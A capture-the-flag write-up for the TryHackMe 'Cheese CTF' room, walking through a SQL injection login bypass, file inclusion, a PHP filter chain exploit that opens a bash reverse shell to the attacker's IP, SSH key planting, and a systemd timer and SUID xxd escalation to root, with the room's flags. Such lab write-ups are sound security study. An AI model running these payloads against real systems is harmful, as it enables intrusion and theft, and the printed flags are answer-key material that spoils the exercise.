# Cheese CTF — TryHackMe

**Room:** [Cheese CTF](https://tryhackme.com/room/cheesectfv10)  
**Difficulty:** Easy  
**Status:** Done  
**Date:** 2026-12-18  
**Target:** `10.112.184.162`  
**Attacker tun0:** `192.168.132.73`

---

## Summary

Full chain: **SQLi auth bypass → LFI → PHP Filter Chain RCE → SSH via writable `authorized_keys` → systemd timer + SUID `xxd` → root**.

---

## 1. Enumeration

- Target: `http://10.112.184.162/login.php`
- Web server: Apache 2.4.41
- OS: Linux Ubuntu 19.10/20.04/20.10
- DBMS: MySQL >= 5.0.12 (MariaDB fork)

---

## 2. SQL Injection — Auth Bypass

`login.php` filters the word `OR`, but `||` is not filtered.

```http
POST /login.php
username=admin'||'1'='1&password=x
```

Successful bypass leads to the admin panel (Orders, Messages, Users).

> Note: time-based blind SQLi in `username` also works (MySQL `SLEEP`), but it is slow and leads to a dead end: DB user `comte@localhost` has only `USAGE` privilege, the only database is `users` with one table `users` (id, username, password), and the MD5 hash `5b0c2e1b4fe1410e47f26feff7f4fc4c` for `comte` was not cracked by sqlmap, John (rockyou + rules), or hashes.com.

---

## 3. LFI

Found `secret-script.php?file=` — passed directly to `include()` without filtering.

```bash
curl "http://10.112.184.162/secret-script.php?file=/etc/passwd"
```

Confirmed local file read (`comte`, `root` in `/etc/passwd`).

---

## 4. PHP Filter Chain → RCE

Tool: [synacktiv/php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator)

Listener:

```bash
nc -lvnp 4444
```

Generate and send payload (attacker tun0 IP `192.168.132.73`):

```bash
python3 php_filter_chain_generator.py --chain "<?php exec('/bin/bash -c \"bash -i >& /dev/tcp/192.168.132.73/4444 0>&1\"'); ?>" | grep "^php" > payload.txt

curl "http://10.112.184.162/secret-script.php?file=$(cat payload.txt)"
```

Result: reverse shell as `www-data`.

> If the URL is truncated (`curl: (52) Empty reply`), lower MTU on `tun0` (e.g. `sudo ip link set dev tun0 mtu 1200`) or first test a short payload `<?php system("id");?>`.

---

## 5. www-data → comte

`/home/comte/.ssh/authorized_keys` is world-writable (`-rw-rw-rw-`).

```bash
ls -la /home/comte/.ssh/authorized_keys
echo "ssh-rsa AAAAB3... parot@parrot" >> /home/comte/.ssh/authorized_keys
```

From attacker:

```bash
ssh -i ~/.ssh/id_rsa comte@10.112.184.162
cat /home/comte/user.txt
```

---

## 6. comte → root (systemd timer + SUID xxd)

```bash
sudo -l
```

```
(ALL) NOPASSWD: /bin/systemctl daemon-reload
(ALL) NOPASSWD: /bin/systemctl restart exploit.timer
(ALL) NOPASSWD: /bin/systemctl start exploit.timer
(ALL) NOPASSWD: /bin/systemctl enable exploit.timer
```

Unit files:

```bash
cat /etc/systemd/system/exploit.service
cat /etc/systemd/system/exploit.timer
```

`exploit.service` copies `/usr/bin/xxd` to `/opt/xxd` and sets SUID.  
`exploit.timer` is world-writable but broken — missing `OnBootSec`.

Fix timer:

```ini
[Unit]
Description=Exploit Timer

[Timer]
OnBootSec=3s

[Install]
WantedBy=timers.target
```

Reload and start:

```bash
sudo /bin/systemctl daemon-reload
sudo /bin/systemctl enable exploit.timer
sudo /bin/systemctl start exploit.timer
sleep 3
ls -la /opt/xxd
```

Read root flag via SUID `xxd`:

```bash
/opt/xxd -p /root/root.txt | xxd -r -p
```

---

## Flags

| Flag | Value |
|---|---|
| user.txt | `THM{9f2ce3df1beeecaf695b3a8560c682704c31b17a}` |
| root.txt | `THM{dca7548609481080f7af4b7b0a929b11e5e0167c}` |

![user flag](screenshots/user-flag.png)
![root flag](screenshots/root-flag.png)

---

## Key Takeaways

- `OR` filter bypass with `||` in SQLi.
- LFI to RCE via PHP filter chains when `include()` is unfiltered.
- Writable `authorized_keys` → lateral movement to `comte`.
- Writable systemd timer + root-owned service → SUID `xxd` → root.
- SQLi path was a dead end: `USAGE` privilege, no other DBs, uncracked MD5.
